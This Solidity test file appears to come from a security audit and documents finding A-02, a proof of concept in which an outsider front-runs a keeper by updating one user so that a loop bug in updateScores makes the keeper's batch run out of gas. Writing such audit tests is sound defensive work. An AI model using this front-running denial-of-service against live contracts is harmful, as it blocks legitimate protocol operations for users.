// SPDX-License-Identifier: BSD-3-Clause
pragma solidity 0.8.13;

import "./BaseA.sol";

/// A-02: updateScores `continue`s on an already-updated user before the unchecked i++, so the loop never
/// advances and burns all gas. Any outsider can update one user of a keeper's batch first (front-run) and make
/// the whole batch fail.
contract A02_UpdateScoresLoop is BaseA {
    function test_A02_alreadyUpdatedUserBricksBatch() public {
        _deploy(address(0), 0);
        address a = _user(1);
        address b = _user(2);
        _setupUser(a, 2_000e18, 1e18);
        _setupUser(b, 2_000e18, 1e18);
        _issue(a, false);
        _issue(b, false);

        vm.prank(admin);
        prime.updateMultipliers(address(vBTC), 3e18, 3e18); // starts a score-update round
        assertEq(prime.pendingScoreUpdates(), 2);

        // attacker updates `a` alone (permissionless)
        address[] memory one = new address[](1);
        one[0] = a;
        vm.prank(address(0xBAD));
        prime.updateScores(one);

        // keeper's batch [a, b] now never terminates
        address[] memory batch = new address[](2);
        batch[0] = a;
        batch[1] = b;
        (bool ok, ) = address(prime).call{ gas: 5_000_000 }(abi.encodeWithSelector(prime.updateScores.selector, batch));
        assertFalse(ok);
        assertEq(prime.pendingScoreUpdates(), 1);
        assertFalse(prime.isScoreUpdated(prime.nextScoreUpdateRoundId(), b));
    }
}
